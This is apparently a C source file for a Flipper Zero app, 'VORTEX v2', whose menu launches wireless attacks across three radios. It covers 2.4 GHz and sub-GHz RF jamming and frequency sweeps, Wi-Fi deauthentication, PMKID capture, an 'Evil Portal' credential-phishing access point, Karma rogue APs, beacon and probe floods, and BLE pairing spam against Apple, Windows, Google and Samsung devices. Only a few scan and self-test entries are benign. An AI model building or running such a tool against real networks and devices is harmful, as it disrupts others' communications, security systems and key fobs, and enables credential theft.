#include "vortex.h"

typedef enum {
    VortexViewMenu,
    VortexViewText,
} VortexView;

typedef struct {
    Gui* gui;
    ViewDispatcher* vd;
    Submenu* menu;
} VortexApp;

static void show_text(VortexApp* app, const char* text) {
    Widget* widget = widget_alloc();
    widget_add_string_multiline_element(
        widget, 0, 0, AlignLeft, AlignTop, FontSecondary, text);

    View* view = widget_get_view(widget);
    view_dispatcher_add_view(app->vd, VortexViewText, view);
    view_dispatcher_switch_to_view(app->vd, VortexViewText);

    furi_delay_ms(2600);

    view_dispatcher_switch_to_view(app->vd, VortexViewMenu);
    view_dispatcher_remove_view(app->vd, VortexViewText);
    widget_free(widget);
}

static void menu_cb(void* context, uint32_t index) {
    VortexApp* app = context;
    char buf[320];

    switch(index) {
    case 0:
        nrf24_run(NrfModeCw, 30);
        show_text(app, "NRF24 CW 2440 MHz\n30 s window closed.");
        break;
    case 1:
        nrf24_run(NrfModeBleAdv, 30);
        show_text(app, "NRF24 BLE Adv\nch 37/38/39\n30 s window closed.");
        break;
    case 2:
        nrf24_run(NrfModeBleReact, 30);
        show_text(app, "NRF24 BLE React\nRPD reactive\n30 s window closed.");
        break;
    case 3:
        nrf24_run(NrfModeBleFull, 30);
        show_text(app, "NRF24 BLE Full\n8 ms dwell per adv ch\n30 s closed.");
        break;
    case 4:
        nrf24_run(NrfModeWifi1, 30);
        show_text(app, "NRF24 WiFi ch 1\n30 s window closed.");
        break;
    case 5:
        nrf24_run(NrfModeWifi6, 30);
        show_text(app, "NRF24 WiFi ch 6\n30 s window closed.");
        break;
    case 6:
        nrf24_run(NrfModeWifi11, 30);
        show_text(app, "NRF24 WiFi ch 11\n30 s window closed.");
        break;
    case 7:
        nrf24_run(NrfModeWifiAll, 30);
        show_text(app, "NRF24 WiFi all 1-13\n5 ms hop\n30 s closed.");
        break;
    case 8:
        nrf24_run(NrfModeAll, 30);
        show_text(app, "NRF24 ALL 2.4G\n126-ch hop\n30 s window closed.");
        break;
    case 9:
        nrf24_run(NrfModeHidDisrupt, 30);
        show_text(app, "NRF24 HID disrupt\n2420-2450 MHz\n30 s closed.");
        break;
    case 10: {
        int8_t rssi[126];
        nrf24_scan(rssi, 126);
        int8_t peak = -100;
        int peak_ch = 0;
        for(int i = 0; i < 126; i++) {
            if(rssi[i] > peak) {
                peak = rssi[i];
                peak_ch = i;
            }
        }
        snprintf(buf, sizeof(buf), "NRF24 scan\npeak ch %d: %d dBm", peak_ch, peak);
        show_text(app, buf);
        break;
    }

    case 11:
        cc1101_jam(CcModeOokCarrier, 30);
        show_text(app, "CC1101 OOK carrier\n433.92 MHz\n30 s window closed.");
        break;
    case 12:
        cc1101_jam(CcModeOok2k, 30);
        show_text(app, "CC1101 OOK 2.38 kHz\n30 s window closed.");
        break;
    case 13:
        cc1101_jam(CcModeOok650, 30);
        show_text(app, "CC1101 OOK 650 kHz\n30 s window closed.");
        break;
    case 14:
        cc1101_jam(CcMode2Fsk2k, 30);
        show_text(app, "CC1101 2FSK 2.38 kHz\n30 s window closed.");
        break;
    case 15:
        cc1101_jam(CcMode2Fsk47k, 30);
        show_text(app, "CC1101 2FSK 47.6 kHz\n30 s window closed.");
        break;
    case 16:
        cc1101_jam(CcMode2Fsk650, 30);
        show_text(app, "CC1101 2FSK 650 kHz\n30 s window closed.");
        break;
    case 17:
        cc1101_jam(CcModeMsk, 30);
        show_text(app, "CC1101 MSK\n30 s window closed.");
        break;
    case 18:
        cc1101_jam(CcModeGfsk, 30);
        show_text(app, "CC1101 GFSK\n30 s window closed.");
        break;
    case 19:
        cc1101_jam(CcModeWhiteNoise, 30);
        show_text(app, "CC1101 white noise\n30 s window closed.");
        break;
    case 20:
        cc1101_jam(CcModeChirp, 30);
        show_text(app, "CC1101 chirp\n30 s window closed.");
        break;
    case 21:
        cc1101_jam(CcModeRandom, 30);
        show_text(app, "CC1101 random pulse\n30 s window closed.");
        break;
    case 22:
        cc1101_jam_sweep(315000000, 348000000, 100000, 30);
        show_text(app, "CC1101 sweep\n315-348 MHz\n30 s closed.");
        break;
    case 23:
        cc1101_jam_sweep(779000000, 928000000, 200000, 30);
        show_text(app, "CC1101 sweep\n779-928 MHz\n30 s closed.");
        break;
    case 24:
        cc1101_listen(10);
        snprintf(
            buf,
            sizeof(buf),
            "CC1101 listen 10 s\npulses: %lu\nmax: %lu us",
            (unsigned long)cc1101_last_pulses(),
            (unsigned long)cc1101_last_max_us());
        show_text(app, buf);
        break;
    case 25:
        cc1101_sweep();
        show_text(app, "CC1101 sweep\n315 / 433.92 / 868.35 / 915\ndone.");
        break;
    case 26:
        cc1101_cell_scan(buf, sizeof(buf));
        show_text(app, buf);
        break;

    case 27:
        esp32_send("scan ap");
        show_text(app, "Marauder: scan ap\nsent.");
        break;
    case 28:
        esp32_send("attack -t deauth");
        show_text(app, "Marauder: deauth sweep\nall scanned APs\nsent.");
        break;
    case 29:
        esp32_send("attack -t deauth -b AA:BB:CC:DD:EE:FF");
        show_text(app, "Marauder: deauth targeted\nreplace BSSID in source.\nsent.");
        break;
    case 30:
        esp32_send("channel -s 6");
        esp32_send("sniffpmkid -c 6 -d");
        show_text(app, "Marauder: PMKID\nch 6, deauth-assisted\nsent.");
        break;
    case 31:
        esp32_send("evilportal -c setap -s FreeWiFi");
        esp32_send("evilportal -c start");
        show_text(app, "Marauder: Evil Portal\nSSID FreeWiFi\nstarted.");
        break;
    case 32:
        esp32_send("attack -t beacon -l");
        show_text(app, "Marauder: beacon spam\nSSID list\nsent.");
        break;
    case 33:
        ble_spam_start("apple");
        show_text(app, "BLE spam: apple\nSour Apple / Juice\nsent.");
        break;
    case 34:
        ble_spam_start("windows");
        show_text(app, "BLE spam: windows\nSwift Pair\nsent.");
        break;
    case 35:
        ble_spam_start("google");
        show_text(app, "BLE spam: google\nFast Pair\nsent.");
        break;
    case 36:
        ble_spam_start("samsung");
        show_text(app, "BLE spam: samsung\nsent.");
        break;
    case 37:
        ble_spam_start("all");
        show_text(app, "BLE spam: all\nfive profiles\nsent.");
        break;
    case 38:
        ble_spam_stop();
        show_text(app, "BLE spam: stop\nsent.");
        break;

    case 39:
        tests_nrf(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 40:
        tests_cc(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 41:
        tests_esp(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 42:
        show_text(
            app,
            "VORTEX v2\nNRF24: 10 modes\nCC1101: 14 mods + sweep\n"
            "ESP32: Marauder + BLE spam\nCELL: detect only (HW limit)\n"
            "Tests: 3 per radio");
        break;

    /* ---- new entries ---- */
    case 43:
        nrf24_hid_target(15);
        show_text(app, "NRF24 HID target\nRPD pre-scan 2420-2450\n15 s closed.");
        break;
    case 44:
        esp32_send("stopscan");
        show_text(app, "Marauder: stopscan\nsent.");
        break;
    case 45:
        esp32_send("attack -t beacon -r");
        show_text(app, "Marauder: beacon random\nrandom SSIDs\nsent.");
        break;
    case 46:
        esp32_send("attack -t probe");
        show_text(app, "Marauder: probe flood\nsent.");
        break;
    case 47:
        esp32_send("karma");
        show_text(app, "Marauder: Karma\nprobe-response rogue AP\nsent.");
        break;
    }
}

int32_t vortex_app(void* p) {
    (void)p;

    VortexApp* app = malloc(sizeof(VortexApp));

    app->gui = furi_record_open(RECORD_GUI);
    app->vd = view_dispatcher_alloc();
    view_dispatcher_attach_to_gui(app->vd, app->gui, ViewDispatcherTypeFullscreen);

    app->menu = submenu_alloc();
    submenu_set_header(app->menu, "VORTEX v2 // RF BENCH");

    submenu_add_item(app->menu, "NRF24 CW 2440", 0, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 BLE Adv", 1, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 BLE React", 2, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 BLE Full", 3, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch1", 4, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch6", 5, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch11", 6, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi all", 7, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 ALL 2.4G", 8, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 HID disrupt", 9, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 Scan", 10, menu_cb, app);

    submenu_add_item(app->menu, "CC OOK carrier", 11, menu_cb, app);
    submenu_add_item(app->menu, "CC OOK 2K", 12, menu_cb, app);
    submenu_add_item(app->menu, "CC OOK 650K", 13, menu_cb, app);
    submenu_add_item(app->menu, "CC 2FSK 2K", 14, menu_cb, app);
    submenu_add_item(app->menu, "CC 2FSK 47K", 15, menu_cb, app);
    submenu_add_item(app->menu, "CC 2FSK 650K", 16, menu_cb, app);
    submenu_add_item(app->menu, "CC MSK", 17, menu_cb, app);
    submenu_add_item(app->menu, "CC GFSK", 18, menu_cb, app);
    submenu_add_item(app->menu, "CC white noise", 19, menu_cb, app);
    submenu_add_item(app->menu, "CC chirp", 20, menu_cb, app);
    submenu_add_item(app->menu, "CC random pulse", 21, menu_cb, app);
    submenu_add_item(app->menu, "CC sweep 315-348", 22, menu_cb, app);
    submenu_add_item(app->menu, "CC sweep 779-928", 23, menu_cb, app);
    submenu_add_item(app->menu, "CC Listen 10s", 24, menu_cb, app);
    submenu_add_item(app->menu, "CC Sweep 4-band", 25, menu_cb, app);
    submenu_add_item(app->menu, "CELL scan (detect)", 26, menu_cb, app);

    submenu_add_item(app->menu, "WiFi Scan AP", 27, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Deauth sweep", 28, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Deauth target", 29, menu_cb, app);
    submenu_add_item(app->menu, "WiFi PMKID", 30, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Evil Portal", 31, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Beacon spam", 32, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam Apple", 33, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam Windows", 34, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam Google", 35, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam Samsung", 36, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam ALL", 37, menu_cb, app);
    submenu_add_item(app->menu, "BLE spam STOP", 38, menu_cb, app);

    submenu_add_item(app->menu, "TEST NRF24", 39, menu_cb, app);
    submenu_add_item(app->menu, "TEST CC1101", 40, menu_cb, app);
    submenu_add_item(app->menu, "TEST ESP32", 41, menu_cb, app);
    submenu_add_item(app->menu, "About VORTEX", 42, menu_cb, app);

    /* ---- new entries ---- */
    submenu_add_item(app->menu, "NRF24 HID target", 43, menu_cb, app);
    submenu_add_item(app->menu, "Marauder stopscan", 44, menu_cb, app);
    submenu_add_item(app->menu, "Marauder beacon rand", 45, menu_cb, app);
    submenu_add_item(app->menu, "Marauder probe flood", 46, menu_cb, app);
    submenu_add_item(app->menu, "Marauder Karma", 47, menu_cb, app);

    view_dispatcher_add_view(app->vd, VortexViewMenu, submenu_get_view(app->menu));
    view_dispatcher_switch_to_view(app->vd, VortexViewMenu);

    view_dispatcher_run(app->vd);

    nrf24_deinit();
    cc1101_deinit();
    esp32_deinit();

    view_dispatcher_remove_view(app->vd, VortexViewMenu);
    submenu_free(app->menu);
    view_dispatcher_free(app->vd);
    furi_record_close(RECORD_GUI);
    free(app);

    return 0;
}
